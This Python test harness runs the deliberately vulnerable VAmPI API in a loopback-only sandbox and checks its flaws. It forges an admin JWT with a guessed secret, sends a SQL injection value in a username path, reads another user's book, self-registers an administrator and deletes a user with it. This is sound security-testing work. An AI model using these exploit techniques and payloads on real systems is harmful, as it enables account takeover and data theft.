"""Runs VAmPI and attacks it, inside a cell that has only a loopback interface.

``vampi_cell.py <checkout> <0|1>`` prints one JSON object. It knows VAmPI and nothing
of audit-core, whose packages the cell does not have: it says what happened, and
``verify.py`` outside says what that means.
"""

from __future__ import annotations

import json
import os
import random
import sys
import threading
import urllib.error
import urllib.request
from collections import defaultdict
from pathlib import Path

root, vulnerable = Path(sys.argv[1]).resolve(), sys.argv[2]
os.chdir(root)
sys.path.insert(0, str(root))
os.environ["vulnerable"] = vulnerable
os.environ["tokentimetolive"] = "600"

SEED = 0

#: Function -> lines of it that ran. A receipt without them could be about a request
#: that never reached the handler.
lines: dict[str, set[int]] = defaultdict(set)


def trace(frame, event, _arg):
    code = frame.f_code
    if not code.co_filename.startswith((str(root / "api_views"), str(root / "models"))):
        return None
    if event == "line":
        lines[code.co_name].add(frame.f_lineno)
    return trace


def interfaces() -> list[str]:
    return [ln.split(":")[0].strip()
            for ln in Path("/proc/net/dev").read_text().splitlines()[2:]]


def main() -> dict:
    import jwt
    from config import vuln_app
    from werkzeug.serving import make_server

    server = make_server("127.0.0.1", 0, vuln_app.app, threaded=True)
    threading.settrace(trace)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{server.server_port}"

    def call(method, path, body=None, token=""):
        request = urllib.request.Request(base + path, method=method, headers={
            "Content-Type": "application/json",
            **({"Authorization": f"Bearer {token}"} if token else {})},
            data=json.dumps(body).encode() if body is not None else None)
        try:
            with urllib.request.urlopen(request, timeout=20) as answer:
                return answer.status, answer.read().decode()
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode()

    def login(name, password):
        status, body = call("POST", "/users/v1/login", {
            "username": name, "password": password})
        if "auth_token" not in body:
            raise SystemExit(f"login as {name} was refused: {status} {body}")
        return json.loads(body)["auth_token"]

    def attack(handler, baseline, adversarial):
        """The status of the legitimate request, then of the attack on the same handler."""
        first = baseline()
        lines[handler].clear()
        second = adversarial()
        return {"baseline": first[0], "adversarial": second[0], "body": second[1][:400],
                "lines_hit": len(lines[handler])}

    out: dict = {"interfaces": interfaces()}
    # /createdb names three books at random out of 100, and the names must be unique, so
    # one run in 34 ended without the administrator.
    random.seed(SEED)
    status, body = call("GET", "/createdb")
    out["VAMPI-002"] = {"open": status == 200 and "populated" in body}
    status, body = call("GET", "/users/v1/_debug")
    out["VAMPI-003"] = {"open": status == 200 and '"password"' in body}
    forged = jwt.encode({"sub": "admin", "exp": 4102444800}, "random", algorithm="HS256")
    status, body = call("GET", "/me", token=forged)
    out["VAMPI-001"] = {"open": status == 200 and json.loads(body)["data"]["admin"] is True}

    out["VAMPI-004"] = attack(
        "get_user",
        lambda: call("GET", "/users/v1/name1"),
        lambda: call("GET", "/users/v1/nobody'%20OR%20'1'='1"))

    owner, other = login("name1", "pass1"), login("name2", "pass2")
    call("POST", "/books/v1", {"book_title": "diary", "secret": "of name1"}, owner)
    out["VAMPI-009"] = attack(
        "get_by_title",
        lambda: call("GET", "/books/v1/diary", token=owner),
        lambda: call("GET", "/books/v1/diary", token=other))

    # Two accounts to delete: one by the administrator, one by the attacker.
    for name in ("victim1", "victim2"):
        call("POST", "/users/v1/register", {
            "username": name, "password": "p", "email": f"{name}@mail.com"})
    call("POST", "/users/v1/register", {
        "username": "mallory", "password": "p", "email": "m@mail.com", "admin": True})
    out["VAMPI-007"] = attack(
        "delete_user",
        lambda: call("DELETE", "/users/v1/victim1", token=login("admin", "pass1")),
        lambda: call("DELETE", "/users/v1/victim2", token=login("mallory", "p")))
    server.shutdown()
    return out


print("\n@@" + json.dumps(main()))
